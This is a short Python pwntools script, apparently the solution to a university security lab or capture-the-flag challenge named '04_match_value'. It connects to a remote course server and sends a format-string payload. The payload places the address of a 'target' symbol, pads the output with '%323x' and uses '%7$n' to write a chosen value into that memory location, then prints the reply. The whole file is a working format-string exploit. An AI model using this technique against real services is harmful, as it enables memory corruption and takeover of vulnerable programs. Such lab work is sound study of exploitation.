from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25194

s = remote(SERVER, PORT, timeout=9999)

elf = ELF("04_match_value")
target_address = elf.symbols["target"]

payload = p32(target_address)  # 32 bits = 4 bytes
payload += b"%323x"  # to write 323 bytes
payload += b"%7$n"   # write to the 7th argument
s.sendline(payload)

s.recvline() # skip prints
s.recvline()

r = s.recvline() 
print(r.decode())